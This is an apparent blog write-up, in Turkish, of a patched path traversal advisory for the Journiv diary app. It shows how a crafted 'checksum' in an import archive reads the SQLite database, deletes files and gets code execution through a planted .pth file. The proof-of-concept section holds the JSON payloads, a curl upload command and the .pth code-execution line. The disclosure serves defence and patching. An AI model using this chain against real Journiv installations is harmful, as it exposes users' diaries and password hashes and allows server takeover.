---
title: "Path traversal in Journiv import leads to arbitrary file read, delete and code execution"
short_title: "Journiv · path traversal → RCE"
slug: journiv-import-path-traversal
advisory_id: "GHSA-m9gj-q3qc-w8mc"
advisory_url: "https://github.com/journiv/journiv-app/security/advisories/GHSA-m9gj-q3qc-w8mc"
product: "Journiv"
affected: "<= 0.1.0-beta.27"
fixed: "0.1.0-beta.28"
severity: "high"
cvss: "8.8"
cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H"
cwe: "CWE-22"
status: "Patched"
date: 2026-12-13 21:02:27 +0300
tags: [path-traversal, rce, file-write, python, open-source]
description: "Journiv'in içe aktarma özelliği, arşivdeki checksum değerini doğrulamadan dosya yoluna ekliyor. Sıradan bir kullanıcı sunucudaki dosyaları okuyabiliyor, silebiliyor ve Celery worker'ında kod çalıştırabiliyor."
timeline:
  - date: 2026-12-13
    event: "Zafiyet, GitHub üzerinden geliştiriciye özel olarak bildirildi"
  - date: 2026-12-13
    event: "Düzeltmeyi içeren 0.1.0-beta.28 sürümü yayımlandı"
  - date: 2026-12-13
    event: "GHSA-m9gj-q3qc-w8mc herkese açık olarak yayımlandı"
---

## Özet

[Journiv](https://github.com/journiv/journiv-app), kendi sunucunda barındırabildiğin bir günlük uygulaması. Kullanıcılar verilerini ZIP olarak dışa aktarıp daha sonra geri yükleyebiliyor. Bu arşivdeki `data.json` dosyasında her medya kaydının bir `checksum` alanı var ve sunucu, dosyanın diskteki yolunu bu değerle kuruyor.

Değer hiçbir doğrulamadan geçmediği için `../` içeren bir `checksum`, işlemi kullanıcının medya klasörünün dışına taşıyor. Tek bir alan üzerinden üç ayrı yetenek elde ediliyor:

- **Okuma:** Uygulamanın erişebildiği bir dosya, saldırganın kendi dışa aktarma arşivine giriyor. SQLite kurulumunda buna tüm kullanıcıların bulunduğu veritabanı da dahil.
- **Silme:** Medya kaydı silindiğinde, işaret ettiği dosya da diskten siliniyor.
- **Yazma:** Hedefte dosya yoksa saldırganın dosyası oraya kopyalanıyor. Bu da kod çalıştırmaya kadar gidiyor.

## Etkilenen bileşen

| Alan | Bilgi |
|---|---|
| **Sürümler** | `0.1.0-beta.27` ve öncesi |
| **Ön koşul** | Sıradan bir kullanıcı hesabı (kayıt varsayılan olarak açık) |
| **Giriş noktası** | `POST /api/v1/import/upload`, `source_type=journiv` |
| **Test ortamı** | Resmî Docker imajı ve resmî SQLite compose dosyası |

## Teknik ayrıntılar

### 1. Değer olduğu gibi alınıyor

İçe aktarma servisi, arşivden gelen `checksum` değerini depolama katmanına doğrudan veriyor:

```python
# app/services/import_service.py
relative_path, checksum, was_deduplicated = self.media_storage_service.store_media(
    source=source_path,
    user_id=str(user_id),
    media_type=media_type_dir,
    extension=source_path.suffix,
    checksum=media_dto.checksum,   # saldırganın kontrolünde
)
```

### 2. Yol bu değerle kuruluyor

Depolama servisi `user_id`, `media_type` ve `extension` içinde `/`, `\` ve `..` arıyor. Listede eksik olan tek parça `checksum`:

```python
# app/services/media_storage_service.py
return f"{user_id}/{media_type}/{checksum}{extension}"
```

Bundan sonra ne olacağını hedefin durumu belirliyor:

| Durum | Sunucunun davranışı | Sonuç |
|---|---|---|
| Hedef dosya var | Kopyalama atlanıyor, kayıt "deduplicated" olarak o dosyaya bağlanıyor | Okuma |
| Hedef dosya yok | Yüklenen dosya hedefe kopyalanıyor | Yazma |
| Kayıt siliniyor | Hedefte `unlink()` çağrılıyor | Silme |

### 3. Dışa aktarma kayıtlı yola güveniyor

```python
# app/services/export_service.py
actual_path = Path(settings.media_root) / media.file_path
```

Yolun `media_root` altında kalıp kalmadığı denetlenmiyor. Oysa aynı dosyada, profil görselleri için `resolve()` ve `relative_to()` kullanan güvenli bir yardımcı fonksiyon zaten var.

## Kavram kanıtı (PoC)

Tüm adımlar kendi kurduğum yerel ortamda, test hesaplarıyla yapıldı. A kullanıcısı yönetici, B kullanıcısı ise sıradan bir hesap.

### Dosya okuma

B, kendi verisini dışa aktarıyor ve arşivdeki `data.json` dosyasına veritabanını gösteren bir medya kaydı ekliyor:

```json
{
  "filename": "poc.db",
  "file_path": "<moment>/<id>_poc.db",
  "checksum": "../../../journiv"
}
```

`.db` uzantısı dosya adından geldiği için yol `/data/journiv.db` olarak çözülüyor. Arşiv geri yükleniyor:

```bash
curl -s -X POST http://localhost:8000/api/v1/import/upload \
  -H "Authorization: Bearer $TOKEN_B" \
  -F source_type=journiv -F file=@evil_read.zip
```

Yanıttaki `"media_files_deduplicated": 1`, sunucunun hedef dosyayı bulup kaydı ona bağladığını gösteriyor. B verisini yeniden dışa aktardığında `journiv.db` arşivin içinden çıkıyor: bütün kullanıcıların e-posta adresleri, Argon2 parola özetleri ve A'nın özel günlük yazıları.

> **NOT** Veritabanı WAL modunda çalıştığı için son yazılan satırlar `journiv.db-wal` dosyasında kalabiliyor. Aynı yöntemle o dosya da alınabiliyor.
{: .note }

### Dosya silme

B, eklediği medya kaydını normal API üzerinden (`DELETE /api/v1/media/<id>`) siliyor. O dosyaya bağlı son kayıt da gidince veritabanı diskten kalkıyor. Yeniden başlatılan uygulama boş bir veritabanıyla açılıyor ve A artık giriş yapamıyor.

### Kod çalıştırma

Python, `site-packages` altındaki `.pth` dosyalarında `import` ile başlayan satırları yorumlayıcı her açıldığında çalıştırır. Worker konteynerinde bu klasör uygulama kullanıcısı tarafından yazılabilir durumda. Bu yüzden `checksum` değeri oraya yönlendiriliyor:

```text
checksum : ../../../../opt/venv/lib/python3.12/site-packages/zz_poc
dosya    : poc.pth
içerik   : import os; os.system('id > /tmp/journiv_rce_poc')
```

Tetiklemek için ek bir işlem gerekmiyor. İmajın kendi sağlık kontrolü 30 saniyede bir yeni bir Python süreci başlatıyor. İçe aktarmadan yaklaşık 20 saniye sonra:

```bash
$ docker exec journiv-celery-worker cat /tmp/journiv_rce_poc
uid=1000(appuser) gid=1000(appuser) groups=1000(appuser),100(users)
```

## Etki

- **Gizlilik:** SQLite kurulumunda tüm kullanıcıların e-postaları, parola özetleri ve günlük içerikleri okunabiliyor.
- **Erişilebilirlik:** Veritabanı silinerek kurulum tamamen sıfırlanabiliyor.
- **Bütünlük:** Worker içinde `appuser` yetkisiyle kod çalıştırılabiliyor. Worker'ın ortam değişkenlerinde `SECRET_KEY` de bulunuyor. Bununla başka kullanıcılar adına token üretilebileceğini düşünüyorum, ancak bu adımı test etmedim.

PostgreSQL kullanan kurulumlarda veritabanı bir dosya olmadığı için doğrudan okunamaz, fakat dosya yazma sorunu kod düzeyinde aynıdır. Testlerimi yalnızca SQLite üzerinde yaptım.

## Düzeltme

`0.1.0-beta.28` sorunu üç noktada kapatıyor:

1. **İçe aktarma:** Arşivdeki `checksum` artık yol için kullanılmıyor, sunucu değeri dosyanın kendisinden yeniden hesaplıyor.
2. **Depolama:** `checksum` içinde `/`, `\` ve `..` reddediliyor. Ek olarak, çözümlenen yolun `media_root` altında kaldığı doğrulanıyor.
3. **Dışa aktarma:** Medya kökünün dışına çıkan kayıtlar arşive eklenmiyor.

```python
# app/services/media_storage_service.py (0.1.0-beta.28)
resolved = (self.media_root / relative_path).resolve()
if not resolved.is_relative_to(self.media_root):
    raise ValueError("resolved media path escapes media root")
```

> **ÖNERİ** Journiv kullanıyorsan `0.1.0-beta.28` veya daha yeni bir sürüme geç. Hemen güncelleyemiyorsan yeni kullanıcı kaydını kapatmak, saldırıyı mevcut hesaplarla sınırlar.
{: .tip }

## Çıkarımlar

- Bir alanın adı `checksum` olduğunda içeriğinin de gerçekten bir özet olduğu varsayılıyor. Dışarıdan geliyorsa o da kullanıcı girdisidir.
- Yol parçalarını tek tek kontrol etmek, bir parça unutulduğunda işe yaramıyor. Sonuçta oluşan yolu doğrulamak hepsini birden kapsıyor.
- Dışa ve içe aktarma özellikleri, normal yükleme akışındaki kontrollerin atlandığı ikinci bir kapı olabiliyor.
